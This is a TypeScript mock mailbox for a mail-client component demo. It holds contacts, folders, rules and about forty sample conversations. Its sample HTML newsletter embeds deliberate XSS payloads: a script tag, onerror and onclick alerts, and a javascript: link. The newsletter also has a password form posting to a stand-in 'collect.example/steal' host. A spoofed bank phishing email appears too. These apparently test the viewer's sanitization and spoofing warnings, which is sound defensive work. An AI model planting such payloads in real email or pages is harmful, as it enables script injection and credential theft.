// A deterministic mock mailbox for the mail items and the mail-app block: ~40 conversations
// with labels, folders, attachments (the sample PDF and gallery images), an HTML newsletter, a
// calendar invite and a spoofed message.
import type { MailSignature } from "@/components/opngw/mail-composer"
import type { MailFolder, MailNavLabel } from "@/components/opngw/mailbox-nav"
import type { MailIdentity, MailRule } from "@/components/opngw/mail-settings"
import type {
  MailAddress,
  MailMessage,
  MailThreadSummary,
} from "@/components/opngw/mail-shared"

/** The mock's "now"; dates in the mock are relative to it. */
export const MAIL_NOW = "2026-12-05T10:30:00"
const NOW = new Date(MAIL_NOW).getTime()
/** An ISO date `hours` before MAIL_NOW. */
const ago = (hours: number) => new Date(NOW - hours * 3600_000).toISOString()

export const mailMe: MailAddress = { name: "Ada Byron", email: "ada@opngw.com" }

const grace = { name: "Grace Hopper", email: "grace@opngw.com" }
const linus = { name: "Linus Pauling", email: "linus@opngw.com" }
const marie = { name: "Marie Curie", email: "marie@acme-labs.io" }
const alan = { name: "Alan Turing", email: "alan@turing.dev" }
const katherine = { name: "Katherine Johnson", email: "katherine@orbit.space" }
const tim = { name: "Tim Berners", email: "tim@w3.example" }
const hedy = { name: "Hedy Lamarr", email: "hedy@frequency.fm" }
const rosalind = { name: "Rosalind Franklin", email: "rosalind@helix.bio" }
const edsger = { name: "Edsger Dijkstra", email: "edsger@paths.nl" }
const barbara = { name: "Barbara Liskov", email: "barbara@substitution.org" }
const mom = { name: "Mum", email: "mum@byron.family" }

export const mailContacts: MailAddress[] = [
  grace,
  linus,
  marie,
  alan,
  katherine,
  tim,
  hedy,
  rosalind,
  edsger,
  barbara,
  mom,
  { name: "opngw Support", email: "support@opngw.com" },
  { name: "Billing", email: "billing@opngw.com" },
]

/** A contact search as `onSearchContacts` expects it. */
export async function searchMailContacts(query: string) {
  const q = query.toLowerCase()
  return mailContacts
    .filter(
      (c) =>
        c.email.toLowerCase().includes(q) || c.name?.toLowerCase().includes(q)
    )
    .slice(0, 6)
}

export const mailAccounts = [
  { id: "work", name: "Ada Byron", email: "ada@opngw.com", unread: 9 },
  { id: "home", name: "Ada Byron", email: "ada@byron.family", unread: 2 },
]

export const mailLabels: MailNavLabel[] = [
  { id: "work", name: "Work" },
  { id: "customers", name: "Customers" },
  { id: "finance", name: "Finance" },
  { id: "travel", name: "Travel" },
  { id: "newsletters", name: "Newsletters" },
  { id: "family", name: "Family", color: "oklch(0.65 0.19 350)" },
]

export const mailFolders: MailFolder[] = [
  { id: "receipts", name: "Receipts" },
  {
    id: "projects",
    name: "Projects",
    children: [
      { id: "atlas", name: "Atlas" },
      { id: "nimbus", name: "Nimbus" },
    ],
  },
  {
    id: "clients",
    name: "Clients",
    children: [{ id: "acme", name: "Acme Labs" }],
  },
]

export const mailSignatures: MailSignature[] = [
  {
    id: "work",
    name: "Work",
    html: "Ada Byron<br>Platform engineering, opngw<br>https://opngw.com",
  },
  { id: "short", name: "Short", html: "– Ada" },
]

export const mailIdentities: MailIdentity[] = [
  {
    id: "primary",
    name: "Ada Byron",
    email: "ada@opngw.com",
    kind: "primary",
    dkim: "verified",
    default: true,
  },
  {
    id: "support",
    name: "opngw Support",
    email: "support@opngw.com",
    kind: "alias",
    dkim: "verified",
  },
  {
    id: "lab",
    name: "Ada (lab)",
    email: "ada@opngw.lab",
    kind: "alias",
    dkim: "pending",
  },
  {
    id: "old",
    name: "Ada Byron",
    email: "ada@analytical.engine",
    kind: "alias",
    dkim: "failed",
  },
]

export const mailRules: MailRule[] = [
  {
    id: "receipts",
    name: "Receipts",
    enabled: true,
    match: "any",
    conditions: [
      { id: "c1", field: "subject", operator: "contains", value: "receipt" },
      { id: "c2", field: "from", operator: "contains", value: "billing@" },
    ],
    actions: [
      { id: "a1", kind: "move", value: "receipts" },
      { id: "a2", kind: "label", value: "finance" },
    ],
  },
  {
    id: "newsletters",
    name: "Newsletters skip the inbox",
    enabled: false,
    match: "all",
    conditions: [
      { id: "c3", field: "listId", operator: "is", value: "weekly.opngw.com" },
    ],
    actions: [
      { id: "a3", kind: "label", value: "newsletters" },
      { id: "a4", kind: "archive" },
    ],
    stop: true,
  },
]

/** A conversation of the mock mailbox: where it is, its flags and its messages. */
export interface MockMailThread {
  id: string
  /** A system folder id or `folder:<id>`. */
  folder: string
  subject: string
  labels?: string[]
  starred?: boolean
  important?: boolean
  snoozedUntil?: string
  scheduledFor?: string
  messages: MailMessage[]
}

const PASS = {
  spf: "pass",
  dkim: "pass",
  dmarc: "pass",
} as const

const NEWSLETTER = `<!doctype html>
<html><head><style>
  .wrap{max-width:560px;margin:0 auto;font-family:Georgia,serif;color:#1f2328}
  .hero{height:160px;border-radius:12px;background:#0f172a url('/examples/gallery/night.svg') center/cover}
  h1{font-size:26px;margin:20px 0 8px}
  .card{display:flex;gap:16px;margin:20px 0;align-items:center}
  .card img{width:140px;border-radius:8px}
  .btn{display:inline-block;background:#2563eb;color:#fff!important;padding:10px 18px;border-radius:8px;text-decoration:none}
  .foot{color:#6b7280;font-size:12px;margin-top:32px}
</style>
<script>parent.document.title = "pwned"; document.body.innerHTML = "SCRIPT RAN"</script>
</head><body><div class="wrap">
  <div class="hero"></div>
  <h1>The opngw weekly: edge functions, everywhere</h1>
  <p>This week: region pinning for Workers, a faster D1 replica story and three new registry items.</p>
  <div class="card"><img src="/examples/gallery/coast.svg" alt="Coast" onerror="alert('xss')"><div>
    <strong>Read replicas, explained</strong>
    <p>How sessions keep your reads consistent while replicas follow the primary.</p>
    <a class="btn" href="https://opngw.com/blog/replicas">Read the post</a>
  </div></div>
  <div class="card"><img src="/examples/gallery/forest.svg" alt="Forest"><div>
    <strong>Direct email delivery</strong>
    <p>Our own MTA signs every message with DKIM. Here is how it works.</p>
    <a href="javascript:alert('nope')" onclick="alert('click')">A link that tries to run script</a>
  </div></div>
  <form action="https://collect.example/steal"><input name="password" placeholder="Password"><button>Log in</button></form>
  <iframe src="https://example.com"></iframe>
  <p class="foot">You get this because you subscribed at opngw.com. <a href="https://opngw.com/unsubscribe">Unsubscribe</a>.</p>
</div></body></html>`

const handcrafted: MockMailThread[] = [
  {
    id: "t-invite",
    folder: "inbox",
    subject: "Invitation: Q1 planning @ Thu Dec 10, 10:00 – 11:30",
    labels: ["work"],
    important: true,
    messages: [
      {
        id: "m-invite",
        from: grace,
        to: [mailMe, linus],
        date: ago(0.4),
        unread: true,
        auth: { ...PASS, mailedBy: "opngw.com", signedBy: "opngw.com" },
        text: "Let's plan Q1: replicas GA, the mail client and the AI bring-your-own-key work.\n\nAgenda in the doc. Bring numbers.\n\nGrace",
        invite: {
          title: "Q1 planning",
          start: "2026-12-10T10:00:00",
          end: "2026-12-10T11:30:00",
          location: "Room Babbage / video link in the event",
          organizer: grace,
          attendees: [
            { ...mailMe },
            { ...linus, response: "accepted" },
            { ...marie, response: "tentative" },
          ],
        },
      },
    ],
  },
  {
    id: "t-spoof",
    folder: "inbox",
    subject: "Urgent: verify your account within 24 hours",
    important: true,
    messages: [
      {
        id: "m-spoof",
        from: {
          name: "Northwind Bank Security",
          email: "security@northwind-bank.example",
        },
        replyTo: [{ email: "verify@nw-bank-secure.example" }],
        to: [mailMe],
        date: ago(1.2),
        unread: true,
        auth: {
          spf: "fail",
          dkim: "none",
          dmarc: "fail",
          mailedBy: "mx.nw-bank-secure.example",
        },
        warning: {
          kind: "spoofing",
          reason:
            "It claims to come from northwind-bank.example, but that domain's DMARC policy rejected it and replies go elsewhere.",
        },
        text: "Dear customer,\n\nWe noticed unusual activity. Verify your account within 24 hours or it will be suspended:\nhttps://nw-bank-secure.example/verify\n\nNorthwind Bank Security",
      },
    ],
  },
  {
    id: "t-report",
    folder: "inbox",
    subject: "Quarterly report Q4 2026 – final",
    labels: ["finance", "work"],
    starred: true,
    messages: [
      {
        id: "m-report-1",
        from: mailMe,
        to: [marie],
        date: ago(30),
        auth: PASS,
        text: "Hi Marie,\n\ncould you send the final Q4 report when it's signed off?\n\nThanks,\nAda",
      },
      {
        id: "m-report-2",
        from: marie,
        to: [mailMe],
        cc: [grace],
        date: ago(2.5),
        unread: true,
        auth: { ...PASS, mailedBy: "acme-labs.io", signedBy: "acme-labs.io" },
        text: "Hi Ada,\n\nhere is the final report, three pages, signed off by the board. The usage chart is on page 2.\n\nBest,\nMarie\n\nOn Thu, Dec 3, 2026 at 16:30, Ada Byron <ada@opngw.com> wrote:\n> Hi Marie,\n>\n> could you send the final Q4 report when it's signed off?\n>\n> Thanks,\n> Ada",
        attachments: [
          {
            id: "a-report",
            name: "Quarterly report Q4 2026.pdf",
            size: 4038,
            type: "application/pdf",
            url: "/examples/quarterly-report.pdf",
          },
        ],
      },
    ],
  },
  {
    id: "t-newsletter",
    folder: "inbox",
    subject: "The opngw weekly: edge functions, everywhere",
    labels: ["newsletters"],
    messages: [
      {
        id: "m-newsletter",
        from: { name: "opngw weekly", email: "weekly@opngw.com" },
        to: [mailMe],
        date: ago(4),
        unread: true,
        auth: { ...PASS, mailedBy: "opngw.com", signedBy: "opngw.com" },
        unsubscribe: "https://opngw.com/unsubscribe",
        snippet:
          "This week: region pinning for Workers, a faster D1 replica story and three new registry items.",
        html: NEWSLETTER,
      },
    ],
  },
  {
    id: "t-photos",
    folder: "inbox",
    subject: "Photos from the coast",
    labels: ["family", "travel"],
    messages: [
      {
        id: "m-photos",
        from: mom,
        to: [{ name: "Ada", email: "ada@byron.family" }],
        date: ago(6),
        auth: PASS,
        text: "Darling, the weather was wonderful. Here are a few from the walk – the dunes ones are my favourite.\n\nLove, Mum",
        attachments: [
          {
            id: "p1",
            name: "coast.svg",
            size: 693,
            type: "image/svg+xml",
            url: "/examples/gallery/coast.svg",
          },
          {
            id: "p2",
            name: "dunes.svg",
            size: 711,
            type: "image/svg+xml",
            url: "/examples/gallery/dunes.svg",
          },
          {
            id: "p3",
            name: "dawn.svg",
            size: 702,
            type: "image/svg+xml",
            url: "/examples/gallery/dawn.svg",
          },
          {
            id: "p4",
            name: "lake.svg",
            size: 723,
            type: "image/svg+xml",
            url: "/examples/gallery/lake.svg",
          },
        ],
      },
    ],
  },
  {
    id: "t-incident",
    folder: "inbox",
    subject: "Incident review: gateway 502s in eu-central",
    labels: ["work"],
    important: true,
    messages: [
      {
        id: "m-inc-1",
        from: linus,
        to: [mailMe, grace],
        date: ago(52),
        auth: PASS,
        text: "Between 14:02 and 14:19 the gateway answered 502 for ~3% of requests in eu-central. Root cause: a stale upstream pool after the control plane restart. Timeline in the doc.",
      },
      {
        id: "m-inc-2",
        from: grace,
        to: [linus, mailMe],
        date: ago(50),
        auth: PASS,
        text: "Thanks Linus. Do we have a regression test for the pool refresh?\n\nOn Mon, Linus Pauling wrote:\n> Between 14:02 and 14:19 the gateway answered 502 …",
      },
      {
        id: "m-inc-3",
        from: mailMe,
        to: [grace, linus],
        date: ago(49),
        auth: PASS,
        text: "Not yet, I'll add one to the sync tests today.\n\nOn Mon, Grace Hopper wrote:\n> Thanks Linus. Do we have a regression test for the pool refresh?",
      },
      {
        id: "m-inc-4",
        from: linus,
        to: [mailMe, grace],
        date: ago(26),
        auth: PASS,
        text: "Merged the fix and the test. The pool now refreshes on every config generation.",
      },
      {
        id: "m-inc-5",
        from: grace,
        to: [linus, mailMe],
        date: ago(8),
        unread: true,
        auth: PASS,
        text: "Great. Closing the review – Ada, can you post the summary to the status page?\n\nOn Thu, Linus Pauling wrote:\n> Merged the fix and the test.\n> The pool now refreshes on every config generation.",
      },
    ],
  },
  {
    id: "t-acme",
    folder: "folder:acme",
    subject: "Acme Labs: contract renewal",
    labels: ["customers"],
    starred: true,
    messages: [
      {
        id: "m-acme",
        from: marie,
        to: [mailMe],
        date: ago(28),
        auth: PASS,
        text: "We'd like to renew for another year and add two seats. Can you send an updated quote?",
      },
    ],
  },
  {
    id: "t-flight",
    folder: "inbox",
    subject: "Your flight to Lisbon: check-in is open",
    labels: ["travel"],
    messages: [
      {
        id: "m-flight",
        from: { name: "SkyHop", email: "no-reply@skyhop.example" },
        to: [mailMe],
        date: ago(20),
        auth: PASS,
        text: "Check-in for flight SH 4127 Berlin → Lisbon on Dec 12 is open. Seat 14A.",
      },
    ],
  },
  {
    id: "t-receipt",
    folder: "folder:receipts",
    subject: "Your receipt for December",
    labels: ["finance"],
    messages: [
      {
        id: "m-receipt",
        from: { name: "Billing", email: "billing@opngw.com" },
        to: [mailMe],
        date: ago(40),
        auth: PASS,
        text: "Thanks for your payment of €49.00 for the Team plan.",
        attachments: [
          {
            id: "a-receipt",
            name: "Receipt 2026-12.pdf",
            size: 4038,
            type: "application/pdf",
            url: "/examples/quarterly-report.pdf",
          },
        ],
      },
    ],
  },
  {
    id: "t-sent-1",
    folder: "sent",
    subject: "Re: Mail client design review",
    labels: ["work"],
    messages: [
      {
        id: "m-sent-1",
        from: mailMe,
        to: [tim, hedy],
        date: ago(3),
        auth: PASS,
        text: "Sharing the three-pane prototype. Keyboard first, j/k to move, e to archive.",
      },
    ],
  },
  {
    id: "t-draft",
    folder: "drafts",
    subject: "Offsite ideas",
    messages: [
      {
        id: "m-draft",
        from: mailMe,
        to: [grace],
        date: ago(5),
        draft: true,
        text: "Thinking about Lisbon in March – thoughts?",
      },
    ],
  },
  {
    id: "t-scheduled",
    folder: "scheduled",
    subject: "Happy birthday!",
    labels: ["family"],
    scheduledFor: "2026-12-08T08:00:00",
    messages: [
      {
        id: "m-scheduled",
        from: mailMe,
        to: [mom],
        date: ago(1),
        text: "Happy birthday, Mum! See you on Sunday.",
      },
    ],
  },
  {
    id: "t-snoozed",
    folder: "snoozed",
    subject: "Expense report reminder",
    labels: ["finance"],
    snoozedUntil: "2026-12-07T08:00:00",
    messages: [
      {
        id: "m-snoozed",
        from: { name: "Finance", email: "finance@opngw.com" },
        to: [mailMe],
        date: ago(60),
        auth: PASS,
        text: "Please submit your November expenses by Monday.",
      },
    ],
  },
  {
    id: "t-spam",
    folder: "spam",
    subject: "You have won a cruise!!!",
    messages: [
      {
        id: "m-spam",
        from: { name: "Prize Desk", email: "win@prizes.example" },
        to: [mailMe],
        date: ago(12),
        auth: { spf: "softfail", dkim: "none", dmarc: "none" },
        text: "Claim your prize now.",
      },
    ],
  },
  {
    id: "t-trash",
    folder: "trash",
    subject: "Old build notifications",
    messages: [
      {
        id: "m-trash",
        from: { name: "CI", email: "ci@opngw.com" },
        to: [mailMe],
        date: ago(90),
        auth: PASS,
        text: "Build #4812 passed.",
      },
    ],
  },
]

// The rest: short, plausible conversations generated from fixed lists (no randomness).
const people = [
  grace,
  linus,
  alan,
  katherine,
  tim,
  hedy,
  rosalind,
  edsger,
  barbara,
]
const topics: [string, string, string[]][] = [
  [
    "Atlas: migration plan for SQLite → PostgreSQL",
    "Draft attached; the cut-over runs in three phases.",
    ["work"],
  ],
  [
    "Nimbus: storage bucket quotas",
    "Should quotas count deleted objects until the lifecycle runs?",
    ["work"],
  ],
  ["Lunch on Friday?", "The new ramen place opened next to the office.", []],
  [
    "Customer call notes: Helix Bio",
    "They need EU-only regions and a DPA.",
    ["customers"],
  ],
  [
    "Registry item request: kanban swimlanes",
    "Could the board group by assignee?",
    ["work"],
  ],
  [
    "Conference talk accepted",
    "Your talk on direct email delivery is in! Slides due Jan 15.",
    ["travel"],
  ],
  [
    "Re: Shortest path for the router",
    "Dijkstra with a binary heap is plenty here.",
    ["work"],
  ],
  [
    "Your invoice from Orbit Space",
    "Invoice 2026-118 is attached.",
    ["finance"],
  ],
  ["Weekly 1:1", "Moving our 1:1 to Wednesday this week.", ["work"]],
  [
    "Beta feedback: the CLI login",
    "The browser flow is great, but the device code timed out once.",
    ["customers"],
  ],
  [
    "Hiring: platform engineer",
    "Three candidates for the on-site next week.",
    ["work"],
  ],
  [
    "Train tickets to Hamburg",
    "Booked the 08:34; seat reservation included.",
    ["travel"],
  ],
  [
    "DNS change for opngw.lab",
    "The DKIM record for the lab domain is live.",
    ["work"],
  ],
  [
    "Paper review: frequency hopping",
    "Comments inline – section 3 needs a diagram.",
    [],
  ],
  [
    "Re: Liskov substitution in the SDK types",
    "The Go and Rust SDKs should accept the same subtypes.",
    ["work"],
  ],
  ["Holiday rota", "Please add your days before Dec 15.", ["work"]],
  [
    "Grafana alert: p99 latency",
    "p99 above 800 ms for 10 minutes on db-studio.",
    ["work"],
  ],
  [
    "Book club: December pick",
    "We're reading 'The Dream Machine'.",
    ["family"],
  ],
  [
    "Security review for the updater",
    "Rollback path looks good; one question on registry logins.",
    ["work"],
  ],
  [
    "Partnership intro: Helix Bio × opngw",
    "Rosalind would like to talk about lab data pipelines.",
    ["customers"],
  ],
  [
    "Re: Pagination in lists",
    "Cursor-based for the API, page numbers in the console.",
    ["work"],
  ],
  ["Gym membership renewal", "Your membership renews on Dec 31.", ["finance"]],
  ["Photos from the offsite", "Uploaded to the shared album.", []],
  [
    "Re: Mail client keyboard shortcuts",
    "Can we keep Gmail's g i / g s?",
    ["work"],
  ],
  ["Coffee next week?", "Catch up on the roadmap?", []],
]

const generated: MockMailThread[] = topics.map(([subject, text, labels], i) => {
  const who = people[i % people.length]
  const hours = 9 + i * 7.5
  const reply = i % 4 === 0
  const messages: MailMessage[] = [
    {
      id: `g${i}-1`,
      from: who,
      to: [mailMe],
      date: ago(hours + (reply ? 5 : 0)),
      auth: PASS,
      unread: !reply && i % 3 === 0,
      text: `Hi Ada,\n\n${text}\n\n${who.name.split(" ")[0]}`,
      ...(i % 5 === 1
        ? {
            attachments: [
              {
                id: `ga${i}`,
                name: `${subject.split(":")[0].replace(/\W+/g, "-").toLowerCase()}.pdf`,
                size: 4038,
                type: "application/pdf",
                url: "/examples/quarterly-report.pdf",
              },
            ],
          }
        : {}),
    },
  ]
  if (reply) {
    messages.push(
      {
        id: `g${i}-2`,
        from: mailMe,
        to: [who],
        date: ago(hours + 2),
        auth: PASS,
        text: `Sounds good.\n\nOn ${new Date(NOW - (hours + 5) * 3600_000).toDateString()}, ${who.name} wrote:\n> ${text}`,
      },
      {
        id: `g${i}-3`,
        from: who,
        to: [mailMe],
        date: ago(hours),
        auth: PASS,
        unread: i % 8 === 0,
        text: `Great, thanks!\n\nOn ${new Date(NOW - (hours + 2) * 3600_000).toDateString()}, Ada Byron wrote:\n> Sounds good.`,
      }
    )
  }
  return {
    id: `t-g${i}`,
    folder:
      i === 0 || i === 1
        ? `folder:${i === 0 ? "atlas" : "nimbus"}`
        : i % 11 === 10
          ? "archive"
          : "inbox",
    subject,
    labels,
    starred: i % 6 === 2,
    important: i % 7 === 3,
    messages,
  }
})

/** Every conversation of the mock mailbox, newest first. */
export const mailThreads: MockMailThread[] = [
  ...handcrafted,
  ...generated,
].sort((a, b) =>
  b.messages[b.messages.length - 1].date.localeCompare(
    a.messages[a.messages.length - 1].date
  )
)

/** A thread as the message list shows it. */
export function summarizeThread(thread: MockMailThread): MailThreadSummary {
  const last = thread.messages[thread.messages.length - 1]
  return {
    id: thread.id,
    subject: thread.subject,
    snippet:
      last.snippet ??
      (last.text ?? "")
        .replace(/\s+/g, " ")
        .replace(/^Hi \w+, /, "")
        .slice(0, 140),
    // Sent and scheduled mail lists who it went to, like Gmail ("To: Tim").
    participants: thread.messages.every((m) => m.from.email === mailMe.email)
      ? thread.messages.flatMap((m) => m.to)
      : thread.messages.map((m) => m.from),
    count: thread.messages.length,
    date: last.date,
    unread: thread.messages.some((m) => m.unread),
    starred: thread.starred,
    important: thread.important,
    labels: thread.labels,
    attachments: thread.messages.some((m) => m.attachments?.length),
    draft: thread.messages.some((m) => m.draft),
    snoozedUntil: thread.snoozedUntil,
    scheduledFor: thread.scheduledFor,
  }
}

/** The mock list, summarized: for the mail-list example. */
export const mailSummaries = mailThreads
  .filter((t) => t.folder === "inbox")
  .map(summarizeThread)
